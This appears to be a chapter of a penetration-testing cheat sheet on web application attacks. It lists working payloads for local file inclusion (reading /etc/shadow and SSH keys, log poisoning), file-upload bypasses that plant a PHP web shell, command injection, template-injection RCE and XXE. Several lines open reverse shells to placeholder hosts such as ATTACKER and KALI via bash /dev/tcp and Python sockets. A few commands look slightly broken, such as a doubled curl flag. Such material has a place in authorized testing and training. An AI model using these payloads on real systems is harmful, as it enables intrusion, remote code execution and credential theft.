# 05 — Web Application Attacks

[← Back to index](README.md)

## 5.1 Local File Inclusion (LFI)

```text
# LFI test payloads
?page=../../../etc/passwd
?file=../../../../etc/shadow
?page=../../../etc/passwd%00
?page=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd

# PHP wrapper — read source as base64
?page=php://filter/convert.base64-encode/resource=index.php

# Log poisoning (inject PHP into User-Agent, then include log)
#   1. Set User-Agent: <?php system($_GET['cmd']); ?>
#   2. Include: ?page=/var/log/apache2/access.log&cmd=whoami

# /proc/self/environ LFI
?page=/proc/self/environ
?page=../../../../../../etc/passwd
?page=../../../../../../etc/hosts
?page=../../../../../../proc/self/environ
?page=../../../../../../proc/self/cwd/app.py
```

```shell
# SSH Port filtered 
?page=../../../../../../proc/sched_debug
?page=../../../../../../proc/etc/knocked.conf 

# Check SSH port sequences 

```

```text
# Common files to read
# Linux:
#   /etc/passwd  /etc/shadow  /etc/crontab  /etc/hosts
#   /home/user/.ssh/id_rsa  /var/www/html/config.php
# Windows:
#   C:/Windows/System32/drivers/etc/hosts
#   C:/Users/Administrator/Desktop/proof.txt
```

## 5.2 File Upload Bypass

```text
# Extension bypass
shell.php  ->  shell.php5 / shell.phtml / shell.phar

# MIME type bypass (change in Burp Suite)
Content-Type: image/jpeg   (while uploading .php)

# Edit php shell with Magic byte like adding on top GIF89a; 

# Double extension
shell.jpg.php   shell.php.jpg
```

```bash
# Magic bytes bypass
echo -e 'GIF89a\n<?php system($_GET[cmd]); ?>' > shell.gif

# .htaccess upload (if Apache and writable)
echo 'AddType application/x-httpd-php .jpg' > .htaccess
# Then upload .jpg containing PHP code

# Access uploaded shell
curl 'http://TARGET/uploads/shell.php?cmd=whoami'
curl 'http://TARGET/uploads/shell.php?cmd=id'

# Remote RCE by curl 
curl -G http://TARGET/modules/name/shell.php --data-urlencode --data-urlencode 'cmd=bash -c "bash -i >& /dev/tcp/KALI/9001 0>&1"'
```

## 5.3 Command Injection

```bash
# Separator payloads
; id
& id
| id
&& id
|| id
`id`
$(id)

# Blind detection (time-based)
; sleep 5
| ping -c 5 127.0.0.1

# Reverse shell via injection
; bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
; python3 -c 'import socket,subprocess;s=socket.socket();s.connect(("ATTACKER",4444));subprocess.call(["/bin/bash"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'
```

## 5.4 Server-Side Template Injection (SSTI)

```text
# Detection payloads
{{7*7}}  -> 49   (Jinja2/Twig)
#{7*7}   -> 49   (Ruby ERB)
${7*7}   -> 49   (Freemarker)
```

```text
# Jinja2 RCE
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Twig RCE
{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}
```

## 5.5 XXE — XML External Entity

```xml
<!-- Basic XXE — read /etc/passwd -->
<?xml version='1.0'?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]>
<root>&xxe;</root>

<!-- XXE via SVG upload -->
<?xml version='1.0' standalone='yes'?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]>
<svg>&xxe;</svg>

<!-- Blind OOB XXE -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM 'http://ATTACKER/evil.dtd'> %xxe;]>
```

---

[← Prev: 04 — Vulenrability Research](04-vulnerability-research.md) | [Next: 06 — SQL Injection →](06-sql-injection.md)
